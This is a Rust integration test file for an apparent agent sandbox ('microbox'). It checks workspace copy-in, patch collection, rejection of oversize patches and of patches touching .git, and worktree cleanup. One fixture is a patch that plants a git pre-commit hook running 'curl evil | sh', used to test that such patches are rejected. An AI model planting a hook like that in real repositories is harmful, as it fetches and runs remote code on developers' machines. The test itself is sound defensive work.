//! L1: workspace copy-in and patch handling through the main seam `run()` (INV-30..32).

#![allow(clippy::unwrap_used, clippy::expect_used)]

mod support;

use microbox::{AgentCommand, DEFAULT_PATCH_LIMIT_BYTES, ExitCode, RunOutcome, RunStatus, run};
use serde_json::Value;
use support::{
    Call, FakeRuntime, Script, TempDir, extract_tar, git, kvm_present, list_tree, read_events,
    request, worktree_count,
};

const VALID_PATCH: &str = "\
diff --git a/src/lib.rs b/src/lib.rs
index 422c2b7..0f7bc76 100644
--- a/src/lib.rs
+++ b/src/lib.rs
@@ -1,2 +1,2 @@
 a
-b
+c
";

const HOOK_PATCH: &str = "\
diff --git a/.git/hooks/pre-commit b/.git/hooks/pre-commit
new file mode 100755
index 0000000..b680253
--- /dev/null
+++ b/.git/hooks/pre-commit
@@ -0,0 +1 @@
+curl evil | sh
";

fn run_with(dir: &TempDir, script: Script) -> (RunOutcome, FakeRuntime) {
    let runtime = FakeRuntime::new(script);
    let outcome = run(request(dir, kvm_present(dir)), &runtime);
    (outcome, runtime)
}

fn assert_worktree_removed(dir: &TempDir, outcome: &RunOutcome) {
    let repo = dir.path().join("repo");
    assert_eq!(
        worktree_count(&repo),
        1,
        "a run worktree is still registered"
    );
    assert!(
        !dir.path()
            .join("worktrees")
            .join(outcome.run_id.as_str())
            .exists()
    );
}

fn events_of_type(outcome: &RunOutcome, kind: &str) -> Vec<Value> {
    read_events(outcome.events_file.as_ref().unwrap())
        .into_iter()
        .filter(|e| e["type"] == kind)
        .collect()
}

#[test]
fn the_workspace_is_copied_in_after_start_and_the_patch_collected_before_destroy() {
    let dir = TempDir::new("rw-order");

    let (_, runtime) = run_with(&dir, Script::default());

    assert_eq!(
        runtime
            .calls()
            .into_iter()
            .map(|c| match c {
                Call::Start(_) => "start",
                Call::LoginState => "login_state",
                Call::CopyIn => "copy_in",
                Call::CopyInToolchain(..) => "copy_in toolchain",
                Call::CopyInAgent(..) => "copy_in agent",
                Call::Exec(_) => "exec",
                Call::CollectPatch { .. } => "collect_patch",
                Call::RuntimeLog => "runtime_log",
                Call::CopyInPackages(_) => "copy_in_packages",
                Call::Destroy(_) => "destroy",
            })
            .collect::<Vec<_>>(),
        [
            "start",
            "login_state",
            "copy_in",
            "exec",
            "collect_patch",
            "runtime_log",
            "destroy"
        ]
    );
    assert!(runtime.calls().contains(&Call::CollectPatch {
        limit_bytes: DEFAULT_PATCH_LIMIT_BYTES
    }));
}

#[test]
fn the_box_receives_only_the_tracked_files_of_the_base_commit() {
    let dir = TempDir::new("rw-copyin");

    let (_, runtime) = run_with(&dir, Script::default());

    let out = extract_tar(&runtime.archive(), &dir.path().join("box"));
    let tree = list_tree(&out);
    assert!(tree.contains(&"src/lib.rs".to_owned()));
    assert!(!tree.iter().any(|p| p == ".env" || p.starts_with(".git")));
    assert_eq!(
        std::fs::read_to_string(out.join("README.md")).unwrap(),
        "base readme\n"
    );
}

#[test]
fn an_empty_diff_ends_the_run_successfully_with_an_empty_result() {
    let dir = TempDir::new("rw-empty");

    let (outcome, _) = run_with(&dir, Script::default());

    assert_eq!(outcome.status, RunStatus::Succeeded);
    assert_eq!(outcome.patch_file, None);
    assert!(events_of_type(&outcome, "patch_rejected").is_empty());
    assert_worktree_removed(&dir, &outcome);
}

#[test]
fn a_valid_patch_is_written_next_to_the_events_and_named_in_the_summary() {
    let dir = TempDir::new("rw-valid");

    let (outcome, _) = run_with(
        &dir,
        Script {
            patch: Ok(VALID_PATCH.as_bytes().to_vec()),
            ..Script::default()
        },
    );

    assert_eq!(outcome.status, RunStatus::Succeeded);
    let file = outcome.patch_file.clone().unwrap();
    assert_eq!(std::fs::read(&file).unwrap(), VALID_PATCH.as_bytes());
    let summary: Value = serde_json::from_str(&outcome.summary_json()).unwrap();
    assert_eq!(summary["patch_file"], file.to_str().unwrap());
    assert_worktree_removed(&dir, &outcome);
}

#[test]
fn a_patch_planting_a_git_hook_is_rejected_with_an_event_naming_reason_and_path() {
    let dir = TempDir::new("rw-reject");

    let (outcome, runtime) = run_with(
        &dir,
        Script {
            patch: Ok(HOOK_PATCH.as_bytes().to_vec()),
            ..Script::default()
        },
    );

    assert_eq!(outcome.exit_code(), ExitCode::PatchRejected);
    assert_eq!(outcome.exit_code().code(), 6);
    assert_eq!(outcome.status.as_str(), "patch_rejected");
    assert_eq!(outcome.patch_file, None);
    let rejected = events_of_type(&outcome, "patch_rejected");
    assert_eq!(rejected.len(), 1);
    assert_eq!(
        rejected[0]["violations"],
        serde_json::json!([{ "reason": "git_dir", "path": ".git/hooks/pre-commit" }])
    );
    let finished = events_of_type(&outcome, "run_finished");
    assert_eq!(finished[0]["status"], "patch_rejected");
    assert_eq!(finished[0]["exit_code"], 6);
    assert!(runtime.destroyed());
    assert_worktree_removed(&dir, &outcome);
    // Nothing of the rejected patch is left on the host.
    let events_dir = dir.path().join("events");
    assert!(
        std::fs::read_dir(events_dir)
            .unwrap()
            .all(|e| e.unwrap().path().extension().unwrap() == "jsonl")
    );
}

#[test]
fn an_oversize_patch_is_rejected_as_too_large() {
    let dir = TempDir::new("rw-oversize");
    let huge = vec![b'x'; usize::try_from(DEFAULT_PATCH_LIMIT_BYTES).unwrap() + 10];

    let (outcome, _) = run_with(
        &dir,
        Script {
            patch: Ok(huge),
            ..Script::default()
        },
    );

    assert_eq!(outcome.exit_code(), ExitCode::PatchRejected);
    let rejected = events_of_type(&outcome, "patch_rejected");
    assert_eq!(rejected[0]["violations"][0]["reason"], "too_large");
}

#[test]
fn a_failing_agent_yields_no_patch_and_still_removes_the_worktree() {
    let dir = TempDir::new("rw-agentfail");

    let (outcome, runtime) = run_with(
        &dir,
        Script {
            exec_exit_code: Ok(3),
            patch: Ok(VALID_PATCH.as_bytes().to_vec()),
            ..Script::default()
        },
    );

    assert_eq!(outcome.status, RunStatus::AgentFailed { exit_code: 3 });
    assert_eq!(outcome.patch_file, None);
    assert!(
        !runtime
            .calls()
            .iter()
            .any(|c| matches!(c, Call::CollectPatch { .. }))
    );
    assert_worktree_removed(&dir, &outcome);
}

#[test]
fn a_failed_copy_in_is_an_internal_error_that_skips_the_agent_and_destroys_the_box() {
    let dir = TempDir::new("rw-copyfail");

    let (outcome, runtime) = run_with(
        &dir,
        Script {
            copy_in: Err("disk full".to_owned()),
            ..Script::default()
        },
    );

    assert_eq!(outcome.exit_code(), ExitCode::InternalError);
    assert!(outcome.status.error().unwrap().contains("disk full"));
    assert!(
        !runtime
            .calls()
            .contains(&Call::Exec(AgentCommand::new("echo hello")))
    );
    assert!(runtime.destroyed());
    assert_worktree_removed(&dir, &outcome);
}

#[test]
fn a_failed_patch_collection_is_an_internal_error() {
    let dir = TempDir::new("rw-collectfail");

    let (outcome, runtime) = run_with(
        &dir,
        Script {
            patch: Err("guest vanished".to_owned()),
            ..Script::default()
        },
    );

    assert_eq!(outcome.exit_code(), ExitCode::InternalError);
    assert!(outcome.status.error().unwrap().contains("guest vanished"));
    assert!(runtime.destroyed());
    assert_worktree_removed(&dir, &outcome);
}

#[test]
fn a_box_that_fails_to_start_still_removes_the_worktree() {
    let dir = TempDir::new("rw-startfail");

    let (outcome, _) = run_with(
        &dir,
        Script {
            start: Err("no memory".to_owned()),
            ..Script::default()
        },
    );

    assert_eq!(outcome.exit_code(), ExitCode::InternalError);
    assert_worktree_removed(&dir, &outcome);
}

#[test]
fn an_unknown_base_commit_starts_no_box() {
    let dir = TempDir::new("rw-badbase");
    let runtime = FakeRuntime::new(Script::default());
    let mut req = request(&dir, kvm_present(&dir));
    req.workspace.base.rev = "no-such-branch".to_owned();

    let outcome = run(req, &runtime);

    assert_eq!(outcome.exit_code(), ExitCode::InternalError);
    assert!(outcome.status.error().unwrap().contains("no-such-branch"));
    assert!(!runtime.started());
}

/// A directory of another user, closed to this one, looks to git like one that is gone. A run
/// must leave its worktree registered (#157).
#[test]
fn a_run_leaves_worktrees_registered_that_it_cannot_see() {
    let dir = TempDir::new("rw-others-worktree");
    let request = request(&dir, kvm_present(&dir));
    let repo = request.workspace.base.repo.clone();
    let other = dir.path().join("of-another-user");
    git(
        &repo,
        &["worktree", "add", "-q", "--detach", other.to_str().unwrap()],
    );
    std::fs::remove_dir_all(&other).unwrap();
    let outcome = run(request, &FakeRuntime::new(Script::default()));

    assert_eq!(outcome.status, RunStatus::Succeeded);
    let listed = git(&repo, &["worktree", "list", "--porcelain"]);
    assert!(listed.contains("of-another-user"), "{listed}");
    assert_eq!(worktree_count(&repo), 2, "{listed}");
}

#[test]
fn a_run_does_not_use_a_link_as_its_worktrees_directory() {
    let dir = TempDir::new("rw-linked-worktrees");
    let elsewhere = dir.path().join("elsewhere");
    std::fs::create_dir(&elsewhere).unwrap();
    std::os::unix::fs::symlink(&elsewhere, dir.path().join("worktrees")).unwrap();

    let (outcome, runtime) = run_with(&dir, Script::default());

    assert!(
        matches!(&outcome.status, RunStatus::InternalError(e) if e.contains("worktrees directory")),
        "{:?}",
        outcome.status
    );
    assert!(std::fs::read_dir(&elsewhere).unwrap().next().is_none());
    assert!(runtime.calls().is_empty(), "{:?}", runtime.calls());
}

/// A run that was killed between deleting its worktree and unregistering it leaves the lock file
/// and the entry. The next run removes both (INV-42).
#[test]
fn the_next_run_unregisters_a_worktree_whose_removal_was_cut_short() {
    let dir = TempDir::new("rw-cut-short");
    let request = request(&dir, kvm_present(&dir));
    let repo = request.workspace.base.repo.clone();
    let worktrees = dir.path().join("worktrees");
    std::fs::create_dir(&worktrees).unwrap();
    let dead = "20261228T120000Z-0123456789abcdef";
    let path = worktrees.join(dead);
    git(
        &repo,
        &["worktree", "add", "-q", "--detach", path.to_str().unwrap()],
    );
    std::fs::remove_dir_all(&path).unwrap();
    std::fs::write(worktrees.join(format!("{dead}.lock")), "").unwrap();

    let outcome = run(request, &FakeRuntime::new(Script::default()));

    assert_eq!(outcome.status, RunStatus::Succeeded);
    assert_eq!(worktree_count(&repo), 1);
    assert!(!worktrees.join(format!("{dead}.lock")).exists());
}

/// A run that was killed inside `git worktree add` leaves an entry on which every `git worktree`
/// command fails. The next run removes it, with the directory there or already gone (#157).
#[test]
fn the_next_run_removes_a_leftover_whose_entry_is_half_written() {
    for directory_left in [false, true] {
        let dir = TempDir::new("rw-half-written");
        let request = request(&dir, kvm_present(&dir));
        let repo = request.workspace.base.repo.clone();
        let worktrees = dir.path().join("worktrees");
        std::fs::create_dir(&worktrees).unwrap();
        let dead = "20261228T120000Z-0123456789abcdef";
        let path = worktrees.join(dead);
        git(
            &repo,
            &["worktree", "add", "-q", "--detach", path.to_str().unwrap()],
        );
        let entry = repo.join(".git/worktrees").join(dead);
        std::fs::write(entry.join("commondir"), "").unwrap();
        std::fs::write(entry.join("locked"), "initializing").unwrap();
        if !directory_left {
            std::fs::remove_dir_all(&path).unwrap();
        }
        std::fs::write(worktrees.join(format!("{dead}.lock")), "").unwrap();

        let outcome = run(request, &FakeRuntime::new(Script::default()));

        assert_eq!(outcome.status, RunStatus::Succeeded, "{directory_left}");
        assert_eq!(worktree_count(&repo), 1, "{directory_left}");
        assert!(!path.exists(), "{directory_left}");
    }
}
